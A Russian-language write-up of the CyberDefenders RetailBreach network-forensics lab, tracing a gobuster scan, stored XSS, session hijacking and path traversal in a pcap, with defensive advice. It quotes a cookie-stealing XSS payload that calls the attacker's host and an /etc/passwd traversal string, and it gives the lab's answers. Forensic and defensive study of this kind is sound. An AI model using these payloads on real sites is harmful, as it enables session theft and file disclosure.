# RetailBreach Lab


| | |
|---|---|
| **Платформа / Событие** | cyberdefenders |
| **Категория** | network forensics |
| **Сложность** | easy |
| **Статус** | done |
| **Дата решения** | 01.12.2026 |
| **Ссылка на таск** | [task](https://cyberdefenders.org/blueteam-ctf-challenges/retailbreach/) |

## TL;DR

Злоумышленник нашел `XSS`, получил куки админа, а затем нашел сервис
уязвимый к `Path Traversal` через что и получил доступ к системным файлам.

## Recon

Ну, мы сходу имеем pcap файл, так что сразу идем в Wireshark.

## Steps

### Q1: Identifying an attacker's IP address is crucial for mapping the attack's extent and planning an effective response. What is the attacker's IP address?

Сразу открываем `Statistics -> Conversations -> IPv4`:
![q1.png](q1.png)

Сразу замечаем подозрительный трафик `14.5k Packets` -- это и есть атакуюущий

Ответ: `111.224.180.128`

### Q2: The attacker used a directory brute-forcing tool to discover hidden paths. Which tool did the attacker use to perform the brute-forcing?

Открываем любой `GET` запрос от данного IP похожий на фаззинг и через `ПКМ -> Follow HTTP` смотрим `User-Agent`:
![q2.png](q2.png)

И замечаем инструмент, который использовал атакующий.
Ответ: `gobuster`

### Q3: Cross-Site Scripting (XSS) allows attackers to inject malicious scripts into web pages viewed by users. Can you specify the XSS payload that the attacker used to compromise the integrity of the web application?

Сначала фильтруем по POST: `http.request.method == "POST"`

Среди прочего проверяем последний POST-запрос в `reviews.php` и через `Follow HTTP` видим следующее:
![q3.png](q3.png)

Ответ: `<script>fetch('http://111.224.180.128/' + document.cookie);</script>`

### Q4: Pinpointing the exact moment an admin user encounters the injected malicious script is crucial for understanding the timeline of a security breach. Can you provide the UTC timestamp when the admin user first visited the page containing the injected malicious script?

Сначала отфильтруем по нужному эндпоинту и ip: `http contains "reviews.php" && ip.src_host != 111.224.180.128`
![q4-ip.png](q4-ip.png)

Теперь нужно открыть первый запрос к этой странице и посмотреть временную метку:
![q4.png](q4.png)


> А выбрали мы именно 2 пакет с номером `10106`, потому что пакет с инъекцией был `10060` (к сожалению, я не делал скрин)

Ответ: `2024-03-29 12:09`

### Q5: The theft of a session token through XSS is a serious security breach that allows unauthorized access. Can you provide the session token that the attacker acquired and used for this unauthorized access?

Именно эту куки мы и видим на прошлом скрине.

Ответ: `lqkctf24s9h9lg67teu8uevn3q`

### Q6: Identifying which scripts have been exploited is crucial for mitigating vulnerabilities in a web application. What is the name of the script that was exploited by the attacker?

Зная IP атакующего и фрейм XSS-пейлоада составим такой фильтр: `ip.src_host == 111.224.180.128 && http && frame.number > 10060`
![q6.png](q6.png)

Ответ: `log_viewer.php`

### Q7: Exploiting vulnerabilities to access sensitive system files is a common tactic used by attackers. Can you identify the specific payload the attacker used to access a sensitive system file?
На предыдущем скрине это все тоже видно

Ответ: `../../../../../etc/passwd`

## Why it works

Ментальная модель: **чему именно приложение доверяло**, почему защита не
сработала, к какому классу bypass'ов это относится.

Атака в RetailBreach построена на двух независимых уязвимостях, которые
атакующий скомбинировал в одну цепочку. Каждая из них эксплуатирует своё
«доверие» приложения:

1. **Stored XSS в `reviews.php` — приложение доверяет пользовательскому
   контенту.** Форма отзывов принимает произвольный HTML/JavaScript и сохраняет
   его в базу/файл без санитизации. Когда администратор открывает страницу с
   отзывами, браузер исполняет внедрённый `<script>` в контексте домена сайта.
   Приложение доверяет тому, что «отзыв — это просто текст», но на самом деле
   это исполняемый код в браузере жертвы.

2. **Path Traversal в `log_viewer.php` — приложение доверяет имени файла.**
   Скрипт принимает параметр (вероятно, `?file=...`) и подставляет его в путь
   к файлу без валидации. Последовательность `../../../../../etc/passwd`
   поднимается выше корня веб-директории и читает системный файл. Приложение
   доверяет, что «пользователь запросит лог из своей папки», но не проверяет,
   что путь не выходит за границы.

3. **Отсутствие CSP и WAF.** Нет Content-Security-Policy, который бы запретил
   inline-скрипты и загрузку с внешнего домена (`111.224.180.128`). Нет WAF,
   который бы отрезал `../` и `<script>` на уровне HTTP.

**Цепочка эксплуатации:**

gobuster брутфорсит директории
1. находит `reviews.php` и `log_viewer.php`
2. POST в `reviews.php` с XSS-пейлоадом (stored XSS)
3. админ открывает reviews.php
4. браузер админа исполняет `<script>fetch('http://111.224.180.128/' + document.cookie)</script>`
5. сессионная кука `lqkctf24s9h9lg67teu8uevn3q` уходит атакующему
6. атакующий использует украденную сессию для доступа к `log_viewer.php`
7. `GET log_viewer.php?file=../../../../../etc/passwd` (path traversal)
8. чтение системных файлов, дальнейшая эскалация

Класс bypass'ов: **Stored XSS + Path Traversal + Session Hijacking**. Это
комбинация OWASP Top 10 2021: A03 (Injection/XSS) и A01 (Broken Access Control).

## Defense

Как закрыть такую дыру правильно, а не «валидировать ввод»:

1. **Основная защита от XSS — контекстное экранирование вывода + CSP.**
   - Все пользовательские данные при выводе в HTML должны проходить через
     HTML-encoding (`<` -> `&lt;`, `>` -> `&gt;`, `"` -> `&quot;`). Это ломает
     любой `<script>`-пейлоад на этапе рендера.
   - Content-Security-Policy с `default-src 'self'; script-src 'self';`
     запрещает inline-скрипты и загрузку с внешних доменов. Даже если XSS
     пройдёт, `fetch('http://111.224.180.128/...')` будет заблокирован
     браузером.
   - HttpOnly-флаг на сессионной куке: `Set-Cookie: session=...; HttpOnly`.
     Тогда `document.cookie` не вернёт сессию, и XSS не сможет её украсть.
     Это ключевая защита в данном сценарии — атака опирается именно на
     доступность куки из JS.

2. **Основная защита от Path Traversal — whitelist имён файлов + chroot.**
   - `log_viewer.php` должен принимать не произвольный путь, а идентификатор
     лога из whitelist (например, `?log=access` -> маппинг на
     `/var/log/app/access.log` на стороне сервера). Пользователь никогда не
     контролирует путь напрямую.
   - Если путь всё же формируется динамически — `realpath()` + проверка, что
     результат начинается с доверенного префикса (`/var/log/app/`).
   - Запуск веб-сервера в chroot-окружении или контейнере: даже при успешном
     `../../..` атакующий упрётся в корень jail, а не в `/etc`.

3. **Вторая линия — WAF и rate-limiting.**
   - WAF (ModSecurity, AWS WAF) с правилами OWASP CRS блокирует `<script>`,
     `../`, `/etc/passwd` на уровне HTTP до попадания в приложение. Менее
     надёжна, чем экранирование, потому что обходится кодированием
     (`%3Cscript%3E`, `..%2f..%2f`), но отсекает скрипт-кидди.
   - Rate-limiting на POST `/reviews.php` и GET `/log_viewer.php` замедляет
     brute-force и автоматическую эксплуатацию.

4. **По умолчанию в современных фреймворках:**
   - Django, Rails, Laravel экранируют вывод по умолчанию (XSS защищён из
     коробки, если не использовать `|safe` / `raw`).
   - PHP-фреймворки (Symfony) тоже экранируют в шаблонах Twig.
   - Чистый PHP (как, вероятно, в этой лабе) — ничего не делает, разработчик
     обязан сам вызывать `htmlspecialchars()`.

## Artifacts

- `psexec-hunt.pcapng` — сетевой дамп (HTTP-трафик атаки)
- `q1.png` — Statistics -> Conversations -> IPv4 (всплеск на `111.224.180.128`)
- `q2.png` — Follow HTTP -> User-Agent: `gobuster`
- `q3.png` — POST в `reviews.php` с XSS-пейлоадом
- `q4-ip.png` — фильтр по `reviews.php` без IP атакующего (первый визит админа)
- `q4.png` — временная метка пакета 10106: `2024-03-29 12:09`
- `q6.png` — запросы атакующего после XSS: `log_viewer.php` и `../../../../../etc/passwd`

## References

- [OWASP Top 10 2021 — A03:2021 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [OWASP Top 10 2021 — A07:2021 XSS](https://owasp.org/Top10/A07_2021-Cross-Site_Scripting/)
- [OWASP — Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
- [PortSwigger — Reflected and Stored XSS](https://portswigger.net/web-security/cross-site-scripting/stored)
- [PortSwigger — Directory Traversal](https://portswigger.net/web-security/file-path-traversal)
- [PortSwigger — Cookie HttpOnly flag](https://portswigger.net/web-security/cookies)
- [MDN — Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [CyberDefenders — RetailBreach Lab](https://cyberdefenders.org/blueteam-ctf-challenges/retailbreach/)
